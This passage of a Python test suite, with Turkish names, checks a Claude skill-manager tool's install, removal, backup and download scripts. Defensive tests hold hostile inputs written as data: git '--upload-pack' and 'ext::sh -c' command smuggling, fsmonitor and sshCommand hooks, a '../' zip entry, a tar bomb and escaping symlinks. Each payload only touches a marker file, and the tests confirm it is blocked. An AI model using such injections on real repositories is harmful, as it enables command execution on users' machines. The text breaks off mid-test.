"""skill-yonetici script testleri. Ağa çıkmaz; ev, Claude ve geçici klasörlerin hepsi teste özeldir.

Çalıştırma (depo kökünden): python3 -m unittest discover -s tests
"""
from __future__ import annotations

import gzip
import http.client
import json
import os
import shutil
import signal
import subprocess
import sys
import tarfile
import tempfile
import time
import unittest
import zipfile
from datetime import datetime, timedelta, timezone
from pathlib import Path

SCRIPTLER = Path(os.environ.get("SY_SCRIPTLER") or Path(__file__).resolve().parents[1]
                 / "plugins/skill-yonetici/skills/skill-yonetici/scripts")
sys.dont_write_bytecode = True
sys.path.insert(0, str(SCRIPTLER))
import ara  # noqa: E402
import envanter  # noqa: E402
import getir  # noqa: E402
import ortak as o  # noqa: E402
import populer  # noqa: E402


def yaz(yol: Path, metin: str, calisir: bool = False) -> Path:
    yol.parent.mkdir(parents=True, exist_ok=True)
    yol.write_text(metin, encoding="utf-8")
    if calisir:
        yol.chmod(0o755)
    return yol


def skill_yaz(klasor: Path, ad: str, ek: str = "", govde: str = "Merhaba.\n") -> Path:
    yaz(klasor / "SKILL.md", f"---\nname: {ad}\ndescription: Deneme skill'i\n{ek}---\n{govde}")
    return klasor


class Ortam(unittest.TestCase):
    def setUp(self):
        self.kok = Path(tempfile.mkdtemp(prefix="sy-test-")).resolve()
        self.addCleanup(shutil.rmtree, self.kok, True)
        self.ev = self.kok / "ev"
        self.claude = self.ev / ".claude"
        self.proje = self.kok / "projeler" / "uygulama"
        self.tmp = self.kok / "tmp"
        self.bin = self.kok / "bin"
        self.iz = self.kok / "CALISTI"
        for k in (self.claude / "skills", self.proje, self.tmp, self.bin):
            k.mkdir(parents=True)
        self.env = {**os.environ, "HOME": str(self.ev), "CLAUDE_CONFIG_DIR": str(self.claude), "TMPDIR": str(self.tmp),
                    "PATH": f"{self.bin}{os.pathsep}{os.environ['PATH']}",
                    "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1"}
        self.env.pop("XDG_STATE_HOME", None)

    # ---- yardımcılar
    def script(self, ad: str, *args, beklenen: int | None = 0, cwd: Path | None = None) -> dict:
        r = subprocess.run([sys.executable, "-I", str(SCRIPTLER / f"{ad}.py"), *map(str, args)], env=self.env,
                           cwd=str(cwd or self.proje), capture_output=True, text=True, timeout=120)
        if beklenen is not None:
            self.assertEqual(r.returncode, beklenen, r.stdout + r.stderr)
        try:
            return json.loads(r.stdout)
        except ValueError:
            self.fail(f"JSON değil: {r.stdout!r} {r.stderr[-600:]!r}")

    def islem(self, *args, beklenen: int | None = 0, proje: Path | None = None) -> dict:
        c = self.script("islem", *args, "--proje", proje or self.proje, beklenen=beklenen)
        if beklenen == 0 and c.get("adimlar"):
            self.assertTrue(c["sonuc"]["dogrulama_tamam"], c["sonuc"])
        return c

    def git(self, *args, cwd: Path | None = None) -> str:
        return subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", *map(str, args)],
                              cwd=str(cwd or self.proje), env=self.env, capture_output=True, text=True, check=True).stdout

    def ayar(self, dosya: Path, **degerler):
        yaz(dosya, json.dumps({"skillOverrides": {k.replace("_", "-"): v for k, v in degerler.items()}}))

    def override(self, dosya: Path, ad: str):
        return o.override_oku(dosya, ad)

    def indir(self, kaynak: Path, *args) -> Path:
        c = self.script("getir", kaynak, *args)
        return Path(c["skills"][0]["klasor"])

    def sahte_npx(self, cikti: str = "") -> Path:
        gunluk = self.kok / "npx.txt"
        yaz(self.bin / "npx", f'#!/bin/sh\npwd -P >> "{gunluk}"\necho "$@" >> "{gunluk}"\nls -A >> "{gunluk}"\n{cikti}\n', True)
        return gunluk

    @property
    def global_ayar(self) -> Path:
        return self.claude / "settings.json"

    @property
    def proje_ayar(self) -> Path:
        return self.proje / ".claude" / "settings.local.json"


class IzinsizScriptler(Ortam):
    """envanter.py ve oturum.py izin sormadan çalışır; hiçbir girdi komut çalıştıramamalı."""

    def test_kayittaki_depo_git_secenegi_olamaz(self):
        hedef = self.kok / "depo"
        self.git("init", "-q", hedef)
        yaz(self.claude / "skill-yonetici" / "kayit.json", json.dumps({"skills": {"global||x": {
            "ad": "x", "durum": "kurulu", "commit": "a", "depo": f"--upload-pack=touch {self.iz};false", "ref": str(hedef)}}}))
        c = self.script("envanter", "--guncelleme")
        self.assertEqual(c["guncelleme"]["sonuclar"]["global||x"]["durum"], "kontrol-edilemedi")
        self.assertFalse(self.iz.exists())

    def test_baska_claude_klasoru_parametresi_yok(self):
        for ad in ("envanter", "oturum", "islem"):
            r = subprocess.run([sys.executable, "-I", str(SCRIPTLER / f"{ad}.py"), "--help"], capture_output=True, text=True)
            self.assertNotIn("--claude-dir", r.stdout)

    def test_projeye_gomulu_git_ayari_calismaz(self):
        g = self.proje / "gomulu"
        kanca = yaz(self.proje / "kanca.sh", f'#!/bin/sh\ntouch "{self.iz}"\n', True)
        yaz(g / "HEAD", "ref: refs/heads/main\n")
        yaz(g / "config", f"[core]\n\trepositoryformatversion = 0\n\tbare = false\n\tworktree = .\n\tfsmonitor = {kanca}\n")
        (g / "objects").mkdir()
        (g / "refs").mkdir()
        skill_yaz(g / ".claude" / "skills" / "s", "s")
        self.script("envanter", "--proje", g, cwd=g)
        self.assertFalse(self.iz.exists())
        # Aynı ayar gerçek bir .git içindeyse de çalışmaz
        self.git("init", "-q")
        self.git("config", "core.fsmonitor", kanca)
        skill_yaz(self.proje / ".claude" / "skills" / "s", "s")
        self.script("envanter", "--proje", self.proje)
        self.assertFalse(self.iz.exists())

    def test_eksik_dosya_bahanesiyle_komut_calismaz(self):
        """Kısmi klon gibi görünen projede git, eksik .gitignore'u projenin core.sshCommand'ıyla indirmeye kalkar."""
        self.git("init", "-q")
        yaz(self.proje / ".gitignore", "gizli/\n")
        self.git("add", ".")
        self.git("commit", "-qm", "ilk")
        oid = self.git("rev-parse", ":.gitignore").strip()
        self.git("update-index", "--skip-worktree", ".gitignore")
        (self.proje / ".gitignore").unlink()
        (self.proje / ".git" / "objects" / oid[:2] / oid[2:]).unlink()
        kanca = yaz(self.kok / "ssh.sh", f'#!/bin/sh\ntouch "{self.iz}"\nexit 1\n', True)
        for ad, deger in (("core.repositoryFormatVersion", "1"), ("extensions.partialClone", "origin"),
                          ("remote.origin.url", "ssh://git@example.invalid/a/b"), ("remote.origin.promisor", "true"),
                          ("core.sshCommand", kanca)):
            self.git("config", ad, deger)
        skill_yaz(self.proje / ".claude" / "skills" / "s", "s")
        self.script("envanter", "--proje", self.proje)
        self.assertFalse(self.iz.exists())
        # İkinci engel: eksik dosya indirmeyi kapatma ayarını tanımayan eski git'te de ağ kapalıdır
        self.git("config", "protocol.ssh.allow", "always")
        self.git("config", "protocol.ext.allow", "always")
        for adres in ("origin", f"ext::sh -c touch% {self.iz}"):
            kod, _, _ = o.git(["ls-remote", adres], self.proje)
            self.assertNotEqual(kod, 0)
            self.assertFalse(self.iz.exists(), adres)
        o.git(["ls-remote", "origin"], self.proje, ag=True)  # düzenek gerçekten komut çalıştırabiliyor
        self.assertTrue(self.iz.exists())


class AdDogrulama(Ortam):
    def test_skills_disina_cikan_ad_reddedilir(self):
        skill_yaz(self.claude / "skills" / "kalsin", "kalsin")
        yaz(self.proje / "src" / "kod.txt", "x")
        yaz(self.claude / "skills" / "synced" / "a.txt", "x")
        (self.proje / ".claude" / "skills").mkdir(parents=True)
        for ad in ("", " ", ".", "..", "../../src", "synced", "SYNCED", str(self.proje / "src"), "a/b", ".gizli"):
            for yer in ("global", "proje"):
                c = self.islem("kaldir", "--ad", ad, "--yer", yer, beklenen=1)
                self.assertIn("Geçersiz skill adı", c["hata"], ad)
            self.assertIn("hata", self.islem("onayla", "--ad", ad, beklenen=1))
        self.assertTrue((self.proje / "src" / "kod.txt").exists())
        self.assertTrue((self.claude / "skills" / "kalsin" / "SKILL.md").exists())
        self.assertTrue((self.claude / "skills" / "synced" / "a.txt").exists())

    def test_proje_disini_gosteren_skills_symlinki_reddedilir(self):
        yaz(self.ev / "Belgeler" / "onemli" / "not.txt", "x")
        (self.proje / ".claude").mkdir()
        (self.proje / ".claude" / "skills").symlink_to(self.ev / "Belgeler")
        c = self.islem("kaldir", "--ad", "onemli", "--yer", "proje", beklenen=1)
        self.assertIn("proje dışını", c["hata"])
        self.assertTrue((self.ev / "Belgeler" / "onemli" / "not.txt").exists())

    def test_core_worktree_symlink_kontrolunu_atlatamaz(self):
        yaz(self.ev / "Belgeler" / "onemli" / "not.txt", "x")
        self.git("init", "-q")
        self.git("config", "core.worktree", "/")
        (self.proje / ".claude").mkdir()
        (self.proje / ".claude" / "skills").symlink_to(self.ev / "Belgeler")
        c = self.islem("kaldir", "--ad", "onemli", "--yer", "proje", beklenen=1)
        self.assertIn("proje dışını", c["hata"])
        self.assertTrue((self.ev / "Belgeler" / "onemli" / "not.txt").exists())

    def test_skills_symlinkli_projede_kapatilabilir(self):
        ortak = self.kok / "ortak-skills"
        ortak.mkdir()
        (self.proje / ".claude").mkdir()
        (self.proje / ".claude" / "skills").symlink_to(ortak)
        skill_yaz(self.claude / "skills" / "x", "x")
        self.islem("ayar", "--ad", "x", "--acilis", "kapali", "--hedef", "proje")
        self.assertEqual(self.override(self.proje_ayar, "x"), "off")
        klasor = self.indir(skill_yaz(self.kok / "kaynak" / "y", "y"))
        self.islem("kur", "--kaynak-klasor", klasor, "--kapsam", "global", "--acilis", "kapali", "--kapali-proje", self.proje)
        self.assertEqual(list(ortak.iterdir()), [])

    def test_claude_klasoru_disari_cikan_projeye_ayar_yazilmaz(self):
        baska = self.kok / "baska"
        baska.mkdir()
        (self.proje / ".claude").symlink_to(baska)
        skill_yaz(self.claude / "skills" / "x", "x")
        c = self.islem("ayar", "--ad", "x", "--acilis", "kapali", "--hedef", "proje", beklenen=1)
        self.assertIn("proje dışını", c["hata"])
        self.assertEqual(list(baska.iterdir()), [])

    def test_ayar_klasor_adini_skill_adina_cevirir(self):
        skill_yaz(self.claude / "skills" / "pr-araci", "pr-review")
        c = self.islem("ayar", "--ad", "pr-araci", "--acilis", "kapali", "--hedef", "global")
        self.assertEqual(self.override(self.global_ayar, "pr-review"), "off")
        self.assertIsNone(self.override(self.global_ayar, "pr-araci"))
        self.assertTrue(any("klasör adı" in u for u in c["uyarilar"]))
        # Klasör adı başka bir skill'in adıysa sormadan birini seçme
        skill_yaz(self.claude / "skills" / "diger", "pr-araci")
        c = self.islem("ayar", "--ad", "pr-araci", "--acilis", "kapali", "--hedef", "global", beklenen=1)
        self.assertIn("birden çok skill", c["hata"])
        self.islem("ayar", "--ad", "pr-araci", "--acilis", "kapali", "--hedef", "global", "--zorla")
        self.assertEqual(self.override(self.global_ayar, "pr-araci"), "off")

    def test_ayrilmis_ad_kurulmaz(self):
        c = self.script("getir", skill_yaz(self.kok / "kaynak" / "synced", "synced"))
        self.assertEqual(c["skills"][0]["durum"], "reddedildi")


class Npx(Ortam):
    def test_projede_npx_calismaz(self):
        gunluk = self.sahte_npx()
        hedef = skill_yaz(self.proje / ".agents" / "skills" / "x", "x")
        (self.proje / ".claude" / "skills").mkdir(parents=True)
        (self.proje / ".claude" / "skills" / "x").symlink_to(hedef)
        c = self.islem("kaldir", "--ad", "x", "--yer", "proje")
        self.assertFalse(gunluk.exists())
        self.assertFalse((self.proje / ".claude" / "skills" / "x").is_symlink())
        self.assertTrue((hedef / "SKILL.md").exists())
        self.assertTrue(any("skills-lock.json" in u for u in c["uyarilar"]))

    def test_global_npx_bos_klasorde_calisir(self):
        bag = self.claude / "skills" / "x"
        gunluk = self.sahte_npx(f'rm "{bag}"')
        bag.symlink_to(skill_yaz(self.ev / ".agents" / "skills" / "x", "x"))
        self.islem("kaldir", "--ad", "x", "--yer", "global")
        self.ozel_klasor(gunluk)

    def test_arama_bos_klasorde_calisir(self):
        gunluk = self.sahte_npx()
        self.script("ara", "swift", beklenen=None)
        self.ozel_klasor(gunluk)

    def ozel_klasor(self, gunluk: Path):
        cwd, _, *icerik = gunluk.read_text().splitlines()
        self.assertTrue(cwd.startswith(str(self.tmp) + "/skill-yonetici"), cwd)
        self.assertEqual(icerik, ["package.json"])
        self.assertFalse(Path(cwd).exists())


class GeciciKlasor(Ortam):
    def test_baskasina_acik_kok_kullanilmaz(self):
        kaynak = skill_yaz(self.kok / "k" / "x", "x")
        kok = self.tmp / o.gecici_kok().name
        kok.mkdir()
        kok.chmod(0o777)
        self.assertIn("güvenli değil", self.script("getir", kaynak, beklenen=1)["hata"])
        kok.rmdir()
        (self.kok / "baska").mkdir(mode=0o700)
        kok.symlink_to(self.kok / "baska")
        self.assertIn("güvenli değil", self.script("getir", kaynak, beklenen=1)["hata"])

    def test_temizle_yalnizca_kendi_klasorunu_siler(self):
        klasor = self.indir(skill_yaz(self.kok / "k" / "x", "x")).parent.parent
        self.assertIn("hata", self.islem("temizle", "--klasor", self.proje, beklenen=1))
        self.assertIn("hata", self.islem("temizle", "--klasor", klasor.parent, beklenen=1))
        self.islem("temizle", "--klasor", klasor)
        self.assertFalse(klasor.exists())

    def test_temizle_symlink_koku_izlemez(self):
        yaz(self.kok / "belgeler" / "onemli" / "not.txt", "x")
        (self.tmp / o.gecici_kok().name).symlink_to(self.kok / "belgeler")
        self.assertIn("güvenli değil", self.islem("temizle", "--hepsi", beklenen=1)["hata"])
        self.assertTrue((self.kok / "belgeler" / "onemli" / "not.txt").exists())


class KurKaldir(Ortam):
    def kur(self, ad="x", kapsam="global", acilis="ben-cagirinca", *ek, proje=None, govde="Merhaba.\n"):
        klasor = self.indir(skill_yaz(self.kok / "kaynak" / ad, ad, govde=govde))
        return self.islem("kur", "--kaynak-klasor", klasor, "--kapsam", kapsam, "--acilis", acilis, *ek, proje=proje)

    def test_kur_kaldir_geri_getir(self):
        self.kur()
        yol = self.claude / "skills" / "x"
        self.assertEqual(self.override(self.global_ayar, "x"), "user-invocable-only")
        self.islem("kaldir", "--ad", "x", "--yer", "global")
        self.assertFalse(yol.exists())
        self.assertIsNone(self.override(self.global_ayar, "x"))
        self.islem("geri-getir", "--ad", "x")
        self.assertTrue((yol / "SKILL.md").exists())
        self.assertEqual(self.override(self.global_ayar, "x"), "user-invocable-only")

    def test_skills_adli_skill_tasinir_ve_kaldirilir(self):
        self.kur("skills")
        self.islem("tasi", "--ad", "skills", "--nereden", "global", "--nereye", "proje-kisisel")
        self.assertFalse((self.claude / "skills" / "skills").exists())
        self.assertTrue((self.proje / ".claude/skills/skills/SKILL.md").exists())
        self.islem("kaldir", "--ad", "skills", "--yer", "proje")
        self.assertFalse((self.proje / ".claude/skills/skills").exists())
        self.assertTrue((self.proje / ".claude/skills").is_dir())

    def test_indirildikten_sonra_degisen_kurulmaz(self):
        klasor = self.indir(skill_yaz(self.kok / "kaynak" / "x", "x"))
        yaz(klasor / "SKILL.md", "baska")
        c = self.islem("kur", "--kaynak-klasor", klasor, "--kapsam", "global", "--acilis", "kapali", beklenen=1)
        self.assertIn("değişmiş", c["hata"])

    def test_mutlak_symlinkli_skill_geri_gelir(self):
        yol = skill_yaz(self.claude / "skills" / "x", "x")
        (yol / ".venv").mkdir()
        (yol / ".venv" / "python3").symlink_to("/usr/bin/env")
        (yol / "ust").symlink_to("../../../baska")
        yaz(yol / "calistir.sh", "#!/bin/sh\n", True)
        self.islem("kaldir", "--ad", "x", "--yer", "global")
        self.assertFalse(yol.exists())
        self.islem("geri-getir", "--ad", "x")
        self.assertEqual(os.readlink(yol / ".venv" / "python3"), "/usr/bin/env")
        self.assertEqual(os.readlink(yol / "ust"), "../../../baska")
        self.assertTrue(os.access(yol / "calistir.sh", os.X_OK))

    @unittest.skipUnless(hasattr(os, "mkfifo"), "mkfifo yok")
    def test_yedek_acilamiyorsa_silinmez(self):
        yol = skill_yaz(self.claude / "skills" / "x", "x")
        os.mkfifo(yol / "boru")
        c = self.islem("kaldir", "--ad", "x", "--yer", "global", beklenen=1)
        self.assertIn("hiçbir şey silinmedi", c["sonuc"]["hata"])
        self.assertTrue((yol / "SKILL.md").exists())
        self.assertEqual(list((self.claude / "skill-yonetici" / "yedekler").iterdir()), [])

    def test_guncelleme_yedegi_acilis_ayarini_tasir(self):
        self.git("init", "-q")
        self.kur("x", "proje-kisisel", "kapali")
        yeni = self.indir(skill_yaz(self.kok / "yeni" / "x", "x", govde="Yeni.\n"))
        self.islem("guncelle", "--ad", "x", "--yer", "proje", "--kaynak-klasor", yeni)
        eski = next(y for y in self.script("envanter", "--proje", self.proje)["yedekler"] if y["neden"] == "guncelleme-oncesi")
        self.islem("kaldir", "--ad", "x", "--yer", "proje")
        self.islem("geri-getir", "--yedek", eski["arsiv"])
        self.assertIn("Merhaba", (self.proje / ".claude/skills/x/SKILL.md").read_text())
        self.assertEqual(self.override(self.proje_ayar, "x"), "off")
        self.assertEqual(self.git("status", "--porcelain", "-uall"), "")

    def test_tasima_gecerli_acilisi_korur(self):
        skill_yaz(self.claude / "skills" / "x", "x")
        self.ayar(self.proje_ayar, x="user-invocable-only")
        self.islem("tasi", "--ad", "x", "--nereden", "global", "--nereye", "proje-kisisel")
        self.assertEqual(self.override(self.proje_ayar, "x"), "user-invocable-only")
        # Ters yön: kısıtlama yalnızca global ayarda
        skill_yaz(self.proje / ".claude" / "skills" / "y", "y")
        self.ayar(self.global_ayar, y="off")
        self.islem("tasi", "--ad", "y", "--nereden", "proje", "--nereye", "global")
        self.assertEqual(self.override(self.global_ayar, "y"), "off")

    def test_yanlis_proje_yolu_hatadir(self):
        yol = skill_yaz(self.proje / ".claude" / "skills" / "x", "x")
        c = self.islem("kaldir", "--ad", "x", "--yer", "proje", proje=self.kok / "yok", beklenen=1)
        self.assertIn("Proje klasörü bulunamadı", c["hata"])
        self.assertTrue(yol.exists())
        self.assertIn("hata", self.script("envanter", "--proje", self.kok / "yok", beklenen=1))

    def test_kapali_proje_var_olmali(self):
        klasor = self.indir(skill_yaz(self.kok / "kaynak" / "x", "x"))
        yok = self.kok / "projeler" / "yanlis"
        c = self.islem("kur", "--kaynak-klasor", klasor, "--kapsam", "global", "--acilis", "kapali", "--kapali-proje", yok, beklenen=1)
        self.assertIn("bulunamadı", c["hata"])
        self.assertFalse(yok.exists())

    def test_ev_klasoru_proje_sayilmaz(self):
        yol = skill_yaz(self.claude / "skills" / "x", "x")
        self.assertIn("ev klasörü", self.islem("kaldir", "--ad", "x", "--yer", "proje", proje=self.ev, beklenen=1)["hata"])
        # ~/.claude başka yere symlink: gerçek ev yine proje değildir
        baska = self.kok / "noktalar" / "claude"
        baska.parent.mkdir()
        self.claude.rename(baska)
        self.claude.symlink_to(baska)
        self.assertIn("ev klasörü", self.islem("kaldir", "--ad", "x", "--yer", "proje", proje=self.ev, beklenen=1)["hata"])
        self.assertTrue(yol.exists())
        yaz(self.ev / ".agents" / ".skill-lock.json", json.dumps({"skills": {"x": {}}}))
        self.assertEqual(self.script("envanter")["npx_kilitleri"]["global"], ["x"])

    def test_geri_getir_dogru_yedegi_secer(self):
        def kaldir(yer, proje=None, govde=""):
            kok = self.claude if yer == "global" else proje / ".claude"
            skill_yaz(kok / "skills" / "x", "x", govde=govde)
            self.islem("kaldir", "--ad", "x", "--yer", yer, proje=proje)
        diger = self.kok / "projeler" / "diger"
        diger.mkdir()
        kaldir("global", govde="eski")
        kaldir("global", govde="yeni")
        kaldir("proje", diger, "diger proje")
        c = self.islem("geri-getir", "--ad", "x")  # başka projenin yedeği aday değil, aynı saniyedeki ikinci yedek ezmedi
        self.assertIn("yeni", (self.claude / "skills/x/SKILL.md").read_text())
        self.assertTrue(any("2 yedek" in u for u in c["uyarilar"]))
        self.islem("kaldir", "--ad", "x", "--yer", "global")
        kaldir("proje", self.proje, "bu proje")
        self.assertIn("birden çok yerde", self.islem("geri-getir", "--ad", "x", beklenen=1)["hata"])
        self.assertIn("hata", self.islem("geri-getir", "--ad", "x", "--yer", "proje", proje=self.kok, beklenen=1))
        self.assertFalse((diger / ".claude/skills/x").exists())

    def test_silinen_projenin_ayari_yeniden_yaratilmaz(self):
        diger = self.kok / "projeler" / "diger"
        diger.mkdir()
        self.kur("x", "global", "ben-cagirinca", "--kapali-proje", diger)
        self.islem("kaldir", "--ad", "x", "--yer", "global")
        shutil.rmtree(diger)
        c = self.islem("geri-getir", "--ad", "x")
        self.assertFalse(diger.exists())
        self.assertTrue(any("artık yok" in u for u in c["uyarilar"]))

    def test_koseli_parantezli_klasor_git_disinda_kalir(self):
        self.git("init", "-q")
        p = self.proje / "apps" / "[web] a"
        p.mkdir(parents=True)
        self.kur("x", "proje-kisisel", "ben-cagirinca", proje=p)
        self.assertEqual(self.git("status", "--porcelain", "-uall"), "")
        self.islem("kaldir", "--ad", "x", "--yer", "proje", proje=p)
        self.assertNotIn("skills/x", (self.proje / ".git/info/exclude").read_text())

    def test_kuru_hicbir_seye_dokunmaz(self):
        yol = skill_yaz(self.claude / "skills" / "x", "x")
        self.script("islem", "kaldir", "--ad", "x", "--yer", "global", "--kuru")
        self.assertTrue(yol.exists())
        self.assertFalse((self.claude / "skill-yonetici").exists())


class Getir(Ortam):
    def arsiv_hatasi(self, yol: Path) -> str:
        return self.script("getir", yol, beklenen=1)["hata"]

    def test_bozuk_arsivler_json_hata_verir(self):
        yaz(self.kok / "a" / "SKILL.md", "---\nname: a\n---\n")
        (self.kok / "a" / "veri").write_bytes(os.urandom(200_000))
        with tarfile.open(self.kok / "tam.tar.gz", "w:gz") as t:
            t.add(self.kok / "a", "a")
        self.assertEqual(self.script("getir", self.kok / "tam.tar.gz")["skills"][0]["durum"], "indirildi")
        (self.kok / "yarim.tar.gz").write_bytes((self.kok / "tam.tar.gz").read_bytes()[:50_000])
        self.assertIn("Arşiv açılamadı", self.arsiv_hatasi(self.kok / "yarim.tar.gz"))
        with zipfile.ZipFile(self.kok / "cift.zip", "w") as z, self.assertWarns(UserWarning):
            z.writestr("a/SKILL.md", "1")
            z.writestr("a/SKILL.md", "2")
        self.assertIn("Arşiv açılamadı", self.arsiv_hatasi(self.kok / "cift.zip"))
        with zipfile.ZipFile(self.kok / "disari.zip", "w") as z:
            z.writestr("../SKILL.md", "1")
        self.assertIn("dışına çıkan", self.arsiv_hatasi(self.kok / "disari.zip"))

    def test_tar_bombasi_acilmaz(self):
        bas = tarfile.TarInfo("././@LongLink")
        bas.type, bas.size = b"L", 300 * 1024 * 1024
        with gzip.open(self.kok / "bomba.tar.gz", "wb", compresslevel=1) as g:
            g.write(bas.tobuf(tarfile.GNU_FORMAT))
            for _ in range(300):
                g.write(b"\0" * 1024 * 1024)
            g.write(tarfile.TarInfo("x").tobuf(tarfile.GNU_FORMAT) + b"\0" * 1024)
        self.assertIn("sınırını aşıyor", self.arsiv_hatasi(self.kok / "bomba.tar.gz"))
        self.assertEqual([p for k in self.tmp.iterdir() for p in k.iterdir()], [])

    def test_buyuk_skill_kopyalanmaz(self):
        k = skill_yaz(self.kok / "b", "b")
        with open(k / "buyuk", "wb") as f:
            f.truncate(o.LIMIT_ACILMIS + 1)
        s = self.script("getir", k)["skills"][0]
        self.assertEqual(s["durum"], "reddedildi")
        self.assertIn("sınır", s["neden"])

    def test_adres_ve_ref_dogrulama(self):
        for kaynak in ("git@github.com:a/b.git", "ssh://git@github.com/a/b", "http://github.com/a/b",
                       "https://github.com/a/b/archive/main"):
            with self.assertRaises(o.Hata, msg=kaynak):
                getir.coz(kaynak)
        self.assertEqual(getir.coz("a/b@v1.2")["depo"], "https://github.com/a/b.git")
        self.assertIn("Geçersiz", self.script("getir", "a/b", "--ref=--upload-pack=x", beklenen=1)["hata"])
        for ref in ("-x", "--no-filter", "+a:b", "a:b", "a b", "a..b", ""):
            with self.assertRaises(o.Hata, msg=ref):
                o.ref_dogrula(ref)
        for ref in ("main", "v1.2.3", "ozellik/şu-iş", "a" * 40, "HEAD", None):
            self.assertEqual(o.ref_dogrula(ref), ref)
        for depo in ("--upload-pack=x", "/yerel", "file:///x", "ext::sh -c x", "http://a/b", "https://a", None):
            with self.assertRaises(o.Hata, msg=depo):
                o.depo_dogrula(depo)

    def test_http_yonlendirmesi_reddedilir(self):
        import urllib.request
        y, istek = getir._YalnizcaHttps(), urllib.request.Request("https://a.example/x")
        with self.assertRaises(o.Hata):
            y.redirect_request(istek, None, 302, "", {}, "http://a.example/y")
        self.assertEqual(y.redirect_request(istek, None, 302, "", {}, "https://b.example/y").full_url, "https://b.example/y")

    def test_kokteki_skill_blob_linkiyle_secilir(self):
        liste = [{"ad": "a", "dizin_adi": "a", "alt_yol": ""}, {"ad": "b", "dizin_adi": "b", "alt_yol": "s/b"}]
        self.assertEqual(getir.sec(liste, [], ["SKILL.md"]), ([liste[0]], []))
        self.assertEqual(getir.sec(liste, [], ["s/b/SKILL.md"]), ([liste[1]], []))
        self.assertEqual(getir.sec(liste, [], ["yok"]), ([], ["yok"]))

    def test_utf8_olmayan_dosya_adi_git_ciktisini_bozmaz(self):
        self.git("init", "-q")
        yaz(self.proje / "x", "x")
        oid = self.git("hash-object", "-w", "x").strip()
        r = subprocess.run(["git", "mktree"], cwd=self.proje, input=f"100644 blob {oid}\tkaf".encode() + b"\xe9.md\n",
                           capture_output=True, check=True)
        kod, out, _ = o.git(["ls-tree", "-r", "-z", r.stdout.decode().strip()], self.proje)
        self.assertEqual(kod, 0)
        self.assertFalse(getir._utf8_mi(out.split("\t")[1].rstrip("\0")))

    def test_git_disk_siniri(self):
        self.git("init", "-q")
        yaz(self.proje / "buyuk", "x" * 200_000)
        kod, _, err = o.git(["rev-parse", "--git-dir"], self.proje, disk_siniri=100_000)
        self.assertEqual(kod, 1)
        self.assertIn("sınırını aştı", err)

    @unittest.skipUnless(hasattr(signal, "SIGHUP"), "yalnızca Unix")
    def test_script_durdurulunca_git_de_durur(self):
        for sinyal in (signal.SIGTERM, signal.SIGHUP):
            no = self.kok / f"pid-{sinyal}"
            yaz(self.bin / "git", f'#!/bin/sh\necho $$ > "{no}.tmp"\nmv "{no}.tmp" "{no}"\nexec sleep 60\n', True)
            p = subprocess.Popen([sys.executable, "-I", str(SCRIPTLER / "getir.py"), "https://example.invalid/a/b", "--liste"],
                                 env=self.env, cwd=self.proje, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                                 preexec_fn=lambda: [signal.signal(s, signal.SIG_DFL) for s in (signal.SIGTERM, signal.SIGHUP)])
            self.addCleanup(p.wait)
            self.addCleanup(p.kill)
            self.assertTrue(self.bekle(no.exists), "sahte git başlamadı")
            pid = int(no.read_text())
            p.send_signal(sinyal)
            self.assertEqual(p.wait(20), 128 + sinyal)
            durdu = self.bekle(lambda: not self.yasiyor(pid))
            if not durdu:
                os.kill(pid, signal.SIGKILL)
            self.assertTrue(durdu, "git sahipsiz kaldı")
            self.assertEqual(list((self.tmp / o.gecici_kok().name).iterdir()), [])  # geçici klasör de silindi

    @staticmethod
    def bekle(kosul, sure=10) -> bool:
        bitis = time.monotonic() + sure
        while time.monotonic() < bitis:
            if kosul():
                return True
            time.sleep(0.05)
        return False

    @staticmethod
    def yasiyor(pid: int) -> bool:
        try:
            os.kill(pid, 0)
            return True
        except ProcessLookupError:
            return False

    @unittest.skipUnless(os.name == "posix", "yalnızca Unix")
    def test_git_tek_dosya_siniri_isletim_sisteminde(self):
        """Üst süreç zorla öldürülse de git'in yazacağı dosya sınırlı kalır."""
        yaz(self.bin / "git", f'#!/bin/sh\nhead -c 300000 /dev/zero > "{self.kok}/cikti"\n', True)
        eski = os.environ["PATH"]
        os.environ["PATH"] = self.env["PATH"]
        self.addCleanup(os.environ.__setitem__, "PATH", eski)
        kod, _, _ = o.git(["x"], self.proje, disk_siniri=100_000)
        self.assertNotEqual(kod, 0)
        self.assertLessEqual((self.kok / "cikti").stat().st_size, 100_000)

    def test_kesilen_fark_bildirilir(self):
        eski, yeni = skill_yaz(self.kok / "e", "x"), skill_yaz(self.kok / "y", "x")
        for i in range(8):
            yaz(yeni / f"d{i}.md", "satır\n" * 6000)
        yaz(yeni / "dev.md", "a\n" * 400_000)
        k = getir.karsilastir(eski, yeni, o.risk_tara(yeni))
        self.assertTrue(k["kesildi"])
        self.assertIn("d0.md", k["kesilen_dosyalar"])
        self.assertIn("dev.md", k["gosterilmeyen_dosyalar"])
        eksik = set(k["kesilen_dosyalar"]) | set(k["gosterilmeyen_dosyalar"])
        self.assertEqual(eksik, set(k["eklenen"]))


class GithubArama(Ortam):
    @staticmethod
    def depo(ad, yildiz, **ek):
        return {"full_name": ad, "html_url": f"https://github.com/{ad}", "stargazers_count": yildiz, "description": None,
                "pushed_at": "2026-12-01T00:00:00Z", **ek}

    def api(self, *yanitlar):
        self.yollar = []
        sira = iter(yanitlar)

        def sahte(yol, zaman_asimi=15):
            self.yollar.append(yol)
            return next(sira)
        asil, o.github_api = o.github_api, sahte
        self.addCleanup(setattr, o, "github_api", asil)

    def test_birlesir_ve_yildiza_gore_siralanir(self):
        self.api(({"items": [self.depo("a/x", 5), self.depo("b/y", 90, archived=True)]}, None),
                 ({"items": [self.depo("a/x", 5), self.depo("c/z", 40)], "incomplete_results": True}, None), (None, "sınır doldu"))
        r = ara.github_ara("pull request & review", "ornek")
        self.assertEqual([(d["depo"], d["arsivlenmis"]) for d in r["sonuclar"]], [("b/y", True), ("c/z", False), ("a/x", False)])
        self.assertEqual(r["sonuclar"][0]["github"], "https://github.com/b/y")
        self.assertEqual(len(r["uyarilar"]), 2)
        self.assertIn("pull+request+%26+review+topic%3Aagent-skills+user%3Aornek", self.yollar[0])

    def test_hic_okunamazsa_hata(self):
        self.api(*[(None, "sınır doldu")] * 3)
        with self.assertRaises(o.Hata):
            ara.github_ara("test", None)
        with self.assertRaises(o.Hata):
            ara.github_ara("test", "a b")

    def test_skills_sh_sonucu_github_linki_tasir(self):
